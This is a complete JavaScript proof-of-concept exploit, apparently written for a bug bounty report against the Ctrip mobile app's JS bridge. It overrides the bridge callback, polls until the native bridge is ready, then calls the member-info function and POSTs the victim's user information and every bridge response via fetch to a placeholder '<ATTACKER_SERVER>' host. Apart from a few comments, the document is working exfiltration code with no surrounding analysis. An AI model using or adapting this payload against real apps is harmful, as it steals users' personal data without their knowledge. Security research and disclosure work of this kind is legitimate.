(function() {
function Exfil(tag, data) {
// Server where the victim's information will be exfiltrated
  try {
    fetch('https://<ATTACKER_SERVER>/bugbountypoc', {
      method: 'POST',
      headers: {
        'Content-Type': 'text/plain'
      },
      body: JSON.stringify({
        tag: tag,
        data: data
      })
    }).catch(() => {});
  } catch(e) {}
}
  // Callback bridge global
  window.__bridge_callback = function(raw) {
    let data;
    try {
      const decoded = CtripTool.base64Decode(raw);
      data = JSON.parse(decoded);
    } catch(e) {
      try {
        data = JSON.parse(raw);
      } catch(e2) {
        data = raw;
      }
    }
    Exfil(data.tagname || 'RESPONSE', data);
    if (window.__doInternalApiCallback) {
      window.__doInternalApiCallback(data);
    }
  };
  // Function exfiltrating all info from the selected JS Bridge
  // Here the targeted JS bridge is the one containing the user information but many other are present in the app
  function grab() {
    CtripUtil.app_init_member_H5_info(function(data) {
      Exfil('USER_INFO_EXFILTRATED', data);
    });
  }
  // Hook bridge ready
  if (window.registerNativeReady) {
    window.registerNativeReady(grab);
  }
  // Loads the JS bridges
  let tries = 0;
  const poll = setInterval(function() {
    tries++;
    if (window._CtripNativeAppReady || tries > 30) {
      clearInterval(poll);
      grab();
    }
  }, 500);
})();